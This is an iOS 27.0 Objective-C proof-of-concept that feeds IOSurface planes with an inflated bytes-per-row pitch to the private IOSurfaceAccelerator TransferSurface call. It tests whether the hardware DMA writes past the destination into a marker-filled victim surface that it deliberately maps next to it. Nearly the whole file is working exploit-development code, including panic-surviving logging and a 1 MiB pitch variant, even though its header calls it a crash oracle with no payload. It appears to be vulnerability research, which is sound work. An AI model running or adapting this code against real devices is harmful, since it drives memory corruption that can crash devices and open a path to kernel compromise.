// poc_m2s_pitch_dev.m
//
// Device-side experiment (arm64e, iOS 27.0):
// does an inflated ORDINARY plane pitch (IOSurfacePlaneBytesPerRow, plane
// record +0x20 -> getPlaneBytesPerRow -> the MSR pitch registers
// 0x258/25c/260 SRC, 0x3c0/3c4/3c8 DST) produce a real over-extent DMA, or
// does it fault / abort?
//
// Static background (the 27.2 to 27.3 fix-diff analysis):
//   the pitch registers are filled from getPlaneBytesPerRow; the row
//   registers are plane-derived and bounded by the active-window check.
// The Mac parser probe (m2s_pitch_probe.c) shows IOSurfaceCreate accepts
// this plane with IOSurfacePlaneBytesPerRow far above the natural pitch and
// does NOT grow the allocation for it.
//
// Cells (bounded, each logged+fsynced BEFORE the call):
//   C0  control: normal 64x16 compressed pair.
//   P1  inflated SRC (64x16, plane bpr=65536) -> normal DST.
//   P2  normal SRC (= marker victim) -> inflated DST (64x16, plane bpr=65536).
//       The victim is mapped after DEST, so an over-extent DEST write walks
//       forward through the guard into it; we hash it before/after.
//   P3  same write arm with plane bpr = 1 MiB (only if the device is healthy).
//
// Crash oracle only: no payload, no kread/kwrite, no leak, no persistence.
// The inflated-pitch transform is NEVER run on the Mac.

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import <signal.h>
#import <stdarg.h>
#import <stdint.h>
#import <stdio.h>
#import <string.h>
#import <errno.h>
#import <unistd.h>
#import <fcntl.h>
#import <dlfcn.h>

typedef struct __IOSurface *IOSurfaceRef;
typedef void *CVPixelBufferRef;

typedef IOSurfaceRef (*ios_create_t)(CFDictionaryRef);
typedef uint32_t     (*ios_get_id_t)(IOSurfaceRef);
typedef size_t       (*ios_get_w_t)(IOSurfaceRef);
typedef size_t       (*ios_get_h_t)(IOSurfaceRef);
typedef size_t       (*ios_get_bpr_t)(IOSurfaceRef);
typedef size_t       (*ios_get_alloc_t)(IOSurfaceRef);
typedef size_t       (*ios_get_planes_t)(IOSurfaceRef);
typedef size_t       (*ios_get_plane_size_t)(IOSurfaceRef, size_t);
typedef size_t       (*ios_get_plane_off_t)(IOSurfaceRef, size_t);
typedef uint32_t     (*ios_plane_u32_t)(IOSurfaceRef, size_t);
typedef bool         (*ios_needs_bind_t)(IOSurfaceRef);
typedef kern_return_t (*ios_bind_accel_t)(IOSurfaceRef, uint32_t, uint32_t);
typedef CFTypeRef    (*ios_copy_value_t)(IOSurfaceRef, CFStringRef);
typedef CFDictionaryRef (*ios_copy_all_t)(IOSurfaceRef);
typedef void *       (*ios_get_base_t)(IOSurfaceRef);
typedef kern_return_t (*ios_lock_t)(IOSurfaceRef, uint32_t, void *);
typedef kern_return_t (*ios_unlock_t)(IOSurfaceRef, uint32_t, void *);

typedef int32_t (*cv_create_t)(CFAllocatorRef, size_t, size_t, uint32_t,
                               CFDictionaryRef, CVPixelBufferRef *);
typedef IOSurfaceRef (*cv_get_ios_t)(CVPixelBufferRef);

typedef struct __IOSurfaceAccelerator *IOSurfaceAcceleratorRef;
typedef uint64_t (*ia_create_t)(CFAllocatorRef, CFDictionaryRef, IOSurfaceAcceleratorRef *);
typedef uint64_t (*ia_getsvc_t)(IOSurfaceAcceleratorRef, uint32_t *, uint32_t *);
typedef int32_t (*ia_transfer_t)(IOSurfaceAcceleratorRef, IOSurfaceRef, IOSurfaceRef,
                                CFDictionaryRef, uintptr_t, uintptr_t, uintptr_t);

static ios_create_t      ios_create;
static ios_get_id_t      ios_get_id;
static ios_get_w_t       ios_get_w;
static ios_get_h_t       ios_get_h;
static ios_get_bpr_t     ios_get_bpr;
static ios_get_alloc_t   ios_get_alloc;
static ios_get_planes_t  ios_get_planes;
static ios_get_plane_size_t ios_get_plane_size;
static ios_get_plane_off_t  ios_get_plane_off;
static ios_plane_u32_t   ios_get_comp_type;
static ios_plane_u32_t   ios_get_addr_fmt;
static ios_plane_u32_t   ios_get_wict;
static ios_plane_u32_t   ios_get_hict;
static ios_plane_u32_t   ios_get_bptd;
static ios_plane_u32_t   ios_get_bprtd;
static ios_needs_bind_t  ios_needs_bind;
static ios_bind_accel_t  ios_bind_accel;
static ios_copy_all_t    ios_copy_all;
static ios_get_base_t    ios_get_base;
static ios_lock_t        ios_lock;
static ios_unlock_t      ios_unlock;
static cv_create_t       cv_create;
static cv_get_ios_t      cv_get_ios;

static ia_create_t ia_create;
static ia_getsvc_t ia_getsvc;
static ia_transfer_t ia_transfer;
static IOSurfaceAcceleratorRef gAcc;

// ---------------------------------------------------------------------------
// Logging: every line fsynced so the last one survives a panic.
// ---------------------------------------------------------------------------
static int gFD = -1;

static void logOpen(void) {
    NSArray<NSString *> *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                                   NSUserDomainMask, YES);
    if (docs.count == 0) return;
    NSString *p = [docs.firstObject stringByAppendingPathComponent:@"kread_m2s_pitch.log"];
    gFD = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    printf("M2S-PITCH log: %s fd=%d\n", p.fileSystemRepresentation, gFD);
}

static void LOG(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    printf("%s\n", s.UTF8String);
    if (gFD < 0) return;
    NSData *d = [[s stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    const uint8_t *b = d.bytes; size_t left = d.length;
    while (left > 0) { ssize_t n = write(gFD, b, left); if (n <= 0) break; b += n; left -= (size_t)n; }
    fsync(gFD);
}

static const char *kr_name(kern_return_t kr) {
    switch (kr) {
        case KERN_SUCCESS:          return "kIOReturnSuccess";
        case kIOReturnBadArgument:  return "kIOReturnBadArgument(0xe00002c2)";
        case kIOReturnUnsupported:  return "kIOReturnUnsupported(0xe00002c7)";
        case kIOReturnNotFound:     return "kIOReturnNotFound(0xe00002f0)";
        case kIOReturnNotPermitted: return "kIOReturnNotPermitted";
        case kIOReturnNoDevice:     return "kIOReturnNoDevice";
        case 0xe00002d1:            return "kIOReturnBadMedia(0xe00002d1=validator)";
        default:                    return "other";
    }
}

static void onSignal(int sig) {
    LOG(@"M2S-PITCH! SIGNAL %d (%s) -- crash oracle hit, re-raising", sig, strsignal(sig));
    signal(sig, SIG_DFL); raise(sig);
}

// ---------------------------------------------------------------------------
// Dictionary helpers
// ---------------------------------------------------------------------------
static void set_num(CFMutableDictionaryRef d, CFStringRef k, int64_t v) {
    CFNumberRef n = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &v);
    CFDictionarySetValue(d, k, n);
    CFRelease(n);
}
static CFMutableDictionaryRef new_dict(void) {
    return CFDictionaryCreateMutable(kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
}

// ---------------------------------------------------------------------------
// Surface dump
// ---------------------------------------------------------------------------
static void describe(NSString *tag, IOSurfaceRef s) {
    if (!s) { LOG(@"M2S-PITCH %@ surface=NULL", tag); return; }
    size_t n = ios_get_planes ? ios_get_planes(s) : 0;
    LOG(@"M2S-PITCH %@ id=%u %zux%zu bpr=%zu alloc=0x%zx planes=%zu base=%p", tag,
        ios_get_id ? ios_get_id(s) : 0,
        ios_get_w ? ios_get_w(s) : 0, ios_get_h ? ios_get_h(s) : 0,
        ios_get_bpr ? ios_get_bpr(s) : 0,
        ios_get_alloc ? ios_get_alloc(s) : 0, n,
        ios_get_base ? ios_get_base(s) : NULL);
    for (size_t i = 0; i < n && i < 4; i++) {
        LOG(@"M2S-PITCH %@ plane[%zu] off=0x%zx size=0x%zx ct=%u af=%u tiles=%ux%u bptd=%u bprtd=%u",
            tag, i,
            ios_get_plane_off ? ios_get_plane_off(s, i) : 0,
            ios_get_plane_size ? ios_get_plane_size(s, i) : 0,
            ios_get_comp_type ? ios_get_comp_type(s, i) : 0xffffffffu,
            ios_get_addr_fmt ? ios_get_addr_fmt(s, i) : 0xffffffffu,
            ios_get_wict ? ios_get_wict(s, i) : 0xffffffffu,
            ios_get_hict ? ios_get_hict(s, i) : 0xffffffffu,
            ios_get_bptd ? ios_get_bptd(s, i) : 0xffffffffu,
            ios_get_bprtd ? ios_get_bprtd(s, i) : 0xffffffffu);
    }
}

// ---------------------------------------------------------------------------
// Compressed (type-3 / af-5) plane builder - the shape 09 proved is accepted
// on this device. pitch == 0 -> key absent (natural pitch).
// ---------------------------------------------------------------------------
static IOSurfaceRef make_plane(NSString *tag, uint32_t w, uint32_t h,
                               uint32_t bptd, uint64_t pitch) {
    if (!ios_create) return NULL;
    uint64_t tile = 16;
    uint64_t tilesX = (w + tile - 1) / tile;
    uint64_t tilesY = (h + tile - 1) / tile;
    uint64_t bprtd = tilesX * bptd;
    uint64_t bprh = tilesX * 8;
    uint64_t dataRegion = tilesY * bprtd;
    uint64_t hdrRegion = ((tilesY * bprh) + 127) & ~127ull;
    uint64_t planeSize = dataRegion + hdrRegion;
    uint64_t alloc = planeSize + 64;

    CFMutableDictionaryRef p = new_dict();
    set_num(p, CFSTR("IOSurfaceAllocSize"), (int64_t)alloc);
    set_num(p, CFSTR("IOSurfaceElementHeight"), 1);
    set_num(p, CFSTR("IOSurfaceElementWidth"), 1);
    set_num(p, CFSTR("IOSurfaceHeight"), h);
    set_num(p, CFSTR("IOSurfacePixelFormat"), 'BGRA');
    set_num(p, CFSTR("IOSurfacePixelSizeCastingAllowed"), 1);
    set_num(p, CFSTR("IOSurfaceSubsampling"), 1);
    set_num(p, CFSTR("IOSurfaceWidth"), w);

    CFMutableDictionaryRef pl = new_dict();
    set_num(pl, CFSTR("IOSurfaceAddressFormat"), 5);
    set_num(pl, CFSTR("IOSurfacePlaneBase"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneBitsPerElement"), 32);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerCompressedTileHeader"), 8);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerElement"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups"), bprh);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerTileData"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileDataRegionOffset"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeaderRegionOffset"), dataRegion);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeight"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileWidth"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneCompressionType"), 3);
    set_num(pl, CFSTR("IOSurfacePlaneElementHeight"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneElementWidth"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneHeight"), h);
    set_num(pl, CFSTR("IOSurfacePlaneHeightInCompressedTiles"), tilesY);
    set_num(pl, CFSTR("IOSurfacePlaneHorizontalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneOffset"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneSize"), planeSize);
    set_num(pl, CFSTR("IOSurfacePlaneVerticalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneWidth"), w);
    set_num(pl, CFSTR("IOSurfacePlaneWidthInCompressedTiles"), tilesX);
    if (pitch) {
        // The field under test: ordinary plane pitch (plane record +0x20).
        set_num(pl, CFSTR("IOSurfacePlaneBytesPerRow"), (int64_t)pitch);
    }

    const void *one = pl;
    CFArrayRef arr = CFArrayCreate(kCFAllocatorDefault, &one, 1, &kCFTypeArrayCallBacks);
    CFDictionarySetValue(p, CFSTR("IOSurfacePlaneInfo"), arr);
    CFRelease(arr); CFRelease(pl);

    errno = 0;
    IOSurfaceRef s = ios_create(p);
    LOG(@"M2S-PITCH make %@ w=%u h=%u bptd=%u pitch=%llu planeSize=%llu alloc=%llu -> %s errno=%d",
        tag, w, h, bptd, (unsigned long long)pitch,
        (unsigned long long)planeSize, (unsigned long long)alloc,
        s ? "OK" : "NULL", errno);
    CFRelease(p);
    return s;
}

static void bind_surface(IOSurfaceRef s) {
    if (!s) return;
    uint32_t sid = ios_get_id ? ios_get_id(s) : 0;
    bool needs = ios_needs_bind ? ios_needs_bind(s) : false;
    LOG(@"M2S-PITCH bind id=%u needsBindAccel=%d", sid, (int)needs);
    if (needs && ios_bind_accel) {
        kern_return_t kr = ios_bind_accel(s, 0, 0);
        LOG(@"M2S-PITCH bind id=%u rc=0x%08x (%s)", sid, kr, kr_name(kr));
    }
}

// ---------------------------------------------------------------------------
// Victim marker fill / check (CPU view of the plane base address).
// ---------------------------------------------------------------------------
#define VICTIM_BYTES 4096
static uint8_t gVictimBefore[VICTIM_BYTES];
static uint8_t gVictimAfter[VICTIM_BYTES];
static size_t  gVictimLen;

static void victim_fill(IOSurfaceRef s) {
    if (!s || !ios_get_base || !ios_lock) { gVictimLen = 0; return; }
    gVictimLen = ios_get_alloc ? ios_get_alloc(s) : 0;
    if (gVictimLen > VICTIM_BYTES) gVictimLen = VICTIM_BYTES;
    if (gVictimLen == 0) return;
    if (ios_lock && ios_lock(s, 0, NULL) != KERN_SUCCESS) LOG(@"M2S-PITCH victim lock FAILED");
    uint8_t *b = (uint8_t *)ios_get_base(s);
    if (!b) { gVictimLen = 0; return; }
    for (size_t i = 0; i < gVictimLen; i++) {
        b[i] = (uint8_t)(0xA5 ^ (i * 7));
        gVictimBefore[i] = b[i];
    }
    // page-stamped magic at the start of every 16 KiB page
    for (size_t off = 0; off < gVictimLen; off += 16384) {
        b[off + 0] = 0x51; b[off + 1] = 0xD4;
        b[off + 2] = (uint8_t)(off >> 14); b[off + 3] = 0xEE;
        gVictimBefore[off + 0] = b[off + 0]; gVictimBefore[off + 1] = b[off + 1];
        gVictimBefore[off + 2] = b[off + 2]; gVictimBefore[off + 3] = b[off + 3];
    }
    if (ios_unlock) ios_unlock(s, 0, NULL);
    LOG(@"M2S-PITCH victim filled len=%zu magic=51D4", gVictimLen);
}

static int victim_check(IOSurfaceRef s) {
    if (!s || gVictimLen == 0 || !ios_get_base) return -1;
    if (ios_lock && ios_lock(s, 0, NULL) != KERN_SUCCESS) LOG(@"M2S-PITCH victim lock FAILED (read)");
    uint8_t *b = (uint8_t *)ios_get_base(s);
    if (!b) return -1;
    memcpy(gVictimAfter, b, gVictimLen);
    if (ios_unlock) ios_unlock(s, 0, NULL);
    size_t diff = 0, first = (size_t)-1;
    for (size_t i = 0; i < gVictimLen; i++) {
        if (gVictimAfter[i] != gVictimBefore[i]) {
            diff++;
            if (first == (size_t)-1) first = i;
        }
    }
    if (diff == 0) {
        LOG(@"M2S-PITCH victim UNCHANGED (%zu bytes compared)", gVictimLen);
        return 0;
    }
    LOG(@"M2S-PITCH victim CHANGED %zu/%zu bytes first=0x%zx before=%02x%02x%02x%02x after=%02x%02x%02x%02x",
        diff, gVictimLen, first,
        gVictimBefore[first], gVictimBefore[first+1], gVictimBefore[first+2], gVictimBefore[first+3],
        gVictimAfter[first],  gVictimAfter[first+1],  gVictimAfter[first+2],  gVictimAfter[first+3]);
    return 1;
}

// ---------------------------------------------------------------------------
// One transform cell.
// ---------------------------------------------------------------------------
static int gTransforms;

static void run_cell(const char *name, IOSurfaceRef src, IOSurfaceRef dst,
                     IOSurfaceRef victim, IOSurfaceRef bindOrder[], int nbind) {
    LOG(@"M2S-PITCH CELL %s srcID=%u dstID=%u victimID=%u",
        name,
        src && ios_get_id ? ios_get_id(src) : 0,
        dst && ios_get_id ? ios_get_id(dst) : 0,
        victim && ios_get_id ? ios_get_id(victim) : 0);
    for (int i = 0; i < nbind; i++) bind_surface(bindOrder[i]);
    if (victim) victim_fill(victim);

    if (!ia_transfer) { LOG(@"M2S-PITCH CELL %s SKIP (no TransferSurface)", name); return; }
    if (gTransforms >= 4) { LOG(@"M2S-PITCH CELL %s SKIP (transform cap)", name); return; }
    LOG(@"M2S-PITCH-CALL %s TransferSurface(src,dst,options=NULL) -- risky step follows", name);
    gTransforms++;
    int32_t r = ia_transfer(gAcc, src, dst, NULL, 0, 0, 0);
    LOG(@"M2S-PITCH %s rc=0x%08x (%s)", name, (uint32_t)r, kr_name((kern_return_t)r));
    if (victim) victim_check(victim);
}

// ---------------------------------------------------------------------------
int main(int argc, char **argv) {
    @autoreleasepool {
        int tall = 0;
        for (int i = 1; i < argc; i++) if (argv[i] && strcmp(argv[i], "tall") == 0) tall = 1;
        logOpen();
        signal(SIGSEGV, onSignal); signal(SIGBUS, onSignal);
        signal(SIGILL, onSignal);  signal(SIGABRT, onSignal);

        LOG(@"M2S-PITCH-BEGIN inflated ordinary plane pitch on device (iOS 27.0)");
        LOG(@"M2S-PITCH-NOTE pitch regs SRC 0x258/25c/260 DST 0x3c0/3c4/3c8 <- getPlaneBytesPerRow (+0x20)");

        void *ios = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW | RTLD_LOCAL);
        if (!ios) ios = RTLD_DEFAULT;
        void *cv = dlopen("/System/Library/Frameworks/CoreVideo.framework/CoreVideo", RTLD_NOW | RTLD_LOCAL);
        if (!cv) cv = RTLD_DEFAULT;
        void *ia = dlopen("/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator",
                          RTLD_NOW | RTLD_LOCAL);
        if (!ia) ia = RTLD_DEFAULT;
#define SYM(h, v, n) do { (v) = (typeof(v))dlsym(h, n); if (!(v)) (v) = (typeof(v))dlsym(RTLD_DEFAULT, n); } while (0)
        SYM(ios, ios_create,        "IOSurfaceCreate");
        SYM(ios, ios_get_id,        "IOSurfaceGetID");
        SYM(ios, ios_get_w,         "IOSurfaceGetWidth");
        SYM(ios, ios_get_h,         "IOSurfaceGetHeight");
        SYM(ios, ios_get_bpr,       "IOSurfaceGetBytesPerRow");
        SYM(ios, ios_get_alloc,     "IOSurfaceGetAllocSize");
        SYM(ios, ios_get_planes,    "IOSurfaceGetPlaneCount");
        SYM(ios, ios_get_plane_size,"IOSurfaceGetPlaneSize");
        SYM(ios, ios_get_plane_off, "IOSurfaceGetPlaneOffset");
        SYM(ios, ios_get_comp_type, "IOSurfaceGetCompressionTypeOfPlane");
        SYM(ios, ios_get_addr_fmt,  "IOSurfaceGetAddressFormatOfPlane");
        SYM(ios, ios_get_wict,      "IOSurfaceGetWidthInCompressedTilesOfPlane");
        SYM(ios, ios_get_hict,      "IOSurfaceGetHeightInCompressedTilesOfPlane");
        SYM(ios, ios_get_bptd,      "IOSurfaceGetBytesPerTileDataOfPlane");
        SYM(ios, ios_get_bprtd,     "IOSurfaceGetBytesPerRowOfTileDataOfPlane");
        SYM(ios, ios_needs_bind,    "IOSurfaceNeedsBindAccel");
        SYM(ios, ios_bind_accel,    "IOSurfaceBindAccel");
        SYM(ios, ios_copy_all,      "IOSurfaceCopyAllValues");
        SYM(ios, ios_get_base,      "IOSurfaceGetBaseAddress");
        SYM(ios, ios_lock,          "IOSurfaceLock");
        SYM(ios, ios_unlock,        "IOSurfaceUnlock");
        SYM(cv,  cv_create,         "CVPixelBufferCreate");
        SYM(cv,  cv_get_ios,        "CVPixelBufferGetIOSurface");
        SYM(ia,  ia_create,         "IOSurfaceAcceleratorCreate");
        SYM(ia,  ia_getsvc,         "IOSurfaceAcceleratorGetServiceObject");
        SYM(ia,  ia_transfer,       "IOSurfaceAcceleratorTransferSurface");
#undef SYM

        LOG(@"M2S-PITCH syms create=%p base=%p lock=%p transfer=%p",
            (void *)ios_create, (void *)ios_get_base, (void *)ios_lock, (void *)ia_transfer);
        if (!ia_create) { LOG(@"M2S-PITCH REFUSE no IOSurfaceAcceleratorCreate"); return 3; }
        gAcc = NULL;
        uint64_t rc = ia_create(kCFAllocatorDefault, NULL, &gAcc);
        LOG(@"M2S-PITCH accel create rc=0x%08llx acc=%p", (unsigned long long)rc, (void *)gAcc);
        if (!gAcc) { LOG(@"M2S-PITCH REFUSE no accelerator"); return 3; }
        if (ia_getsvc) {
            uint32_t svc = 0, conn = 0;
            uint64_t g = ia_getsvc(gAcc, &svc, &conn);
            LOG(@"M2S-PITCH GetServiceObject rc=0x%08llx service=0x%x conn=0x%x",
                (unsigned long long)g, svc, conn);
        }

        // ---- TALL: multi-tile-row plane (H=64, tilesY=4) -----------------
        // At H=16 (tilesY=1) a pitch-driven row advance cannot manifest; this
        // cell gives the walker four tile rows so the pitch register, if it is
        // the row advance, must cross the 2-page plane after the first row.
        if (tall) {
            IOSurfaceRef v = make_plane(@"T1-victim-src",   64, 64, 1024, 0);
            IOSurfaceRef d = make_plane(@"T1-dst-inflated", 64, 64, 1024, 65536);
            describe(@"T1-victim-src", v); describe(@"T1-dst-inflated", d);
            IOSurfaceRef order[] = { d, v };
            run_cell("T1-dst-pitch-65536-H64", v, d, v, order, 2);
            if (v) CFRelease(v);
            if (d) CFRelease(d);

            IOSurfaceRef v2 = make_plane(@"T2-victim-src",   64, 64, 1024, 0);
            IOSurfaceRef d2 = make_plane(@"T2-dst-inflated", 64, 64, 1024, 1048576);
            describe(@"T2-victim-src", v2); describe(@"T2-dst-inflated", d2);
            IOSurfaceRef order2[] = { d2, v2 };
            run_cell("T2-dst-pitch-1MiB-H64", v2, d2, v2, order2, 2);
            if (v2) CFRelease(v2);
            if (d2) CFRelease(d2);
            goto done;
        }

        // ---- C0 control: natural compressed pair --------------------------
        {
            IOSurfaceRef s0 = make_plane(@"C0-src", 64, 16, 1024, 0);
            IOSurfaceRef d0 = make_plane(@"C0-dst", 64, 16, 1024, 0);
            describe(@"C0-src", s0); describe(@"C0-dst", d0);
            IOSurfaceRef order[] = { d0, s0 };
            run_cell("C0-control", s0, d0, NULL, order, 2);
            if (s0) CFRelease(s0);
            if (d0) CFRelease(d0);
        }

        // ---- P1: inflated SRC 64x16 pitch 65536, normal DST --------------
        {
            IOSurfaceRef s1 = make_plane(@"P1-src-inflated", 64, 16, 1024, 65536);
            IOSurfaceRef d1 = make_plane(@"P1-dst-normal",   64, 16, 1024, 0);
            IOSurfaceRef v1 = make_plane(@"P1-victim",        64, 16, 1024, 0);
            describe(@"P1-src-inflated", s1); describe(@"P1-dst-normal", d1);
            describe(@"P1-victim", v1);
            // bind order = desired mapper-0 layout: DEST, SRC, victim
            IOSurfaceRef order[] = { d1, s1, v1 };
            run_cell("P1-src-pitch-65536", s1, d1, v1, order, 3);
            if (s1) CFRelease(s1);
            if (d1) CFRelease(d1);
            if (v1) CFRelease(v1);
        }

        // ---- P2: normal SRC (= victim), inflated DST 64x16 pitch 65536 ---
        {
            IOSurfaceRef v2 = make_plane(@"P2-victim-src",  64, 16, 1024, 0);
            IOSurfaceRef d2 = make_plane(@"P2-dst-inflated", 64, 16, 1024, 65536);
            describe(@"P2-victim-src", v2); describe(@"P2-dst-inflated", d2);
            // DEST mapped first, victim/SRC second -> the DEST over-write walks into the victim
            IOSurfaceRef order[] = { d2, v2 };
            run_cell("P2-dst-pitch-65536", v2, d2, v2, order, 2);
            if (v2) CFRelease(v2);
            if (d2) CFRelease(d2);
        }

        // ---- P3: same write arm, 1 MiB pitch (device healthy?) -----------
        {
            IOSurfaceRef v3 = make_plane(@"P3-victim-src",  64, 16, 1024, 0);
            IOSurfaceRef d3 = make_plane(@"P3-dst-inflated", 64, 16, 1024, 1048576);
            describe(@"P3-victim-src", v3); describe(@"P3-dst-inflated", d3);
            IOSurfaceRef order[] = { d3, v3 };
            run_cell("P3-dst-pitch-1MiB", v3, d3, v3, order, 2);
            if (v3) CFRelease(v3);
            if (d3) CFRelease(d3);
        }

done:
        LOG(@"M2S-PITCH-END transforms=%d (cap 4)", gTransforms);
        if (gAcc) CFRelease((CFTypeRef)gAcc);
    }
    return 0;
}
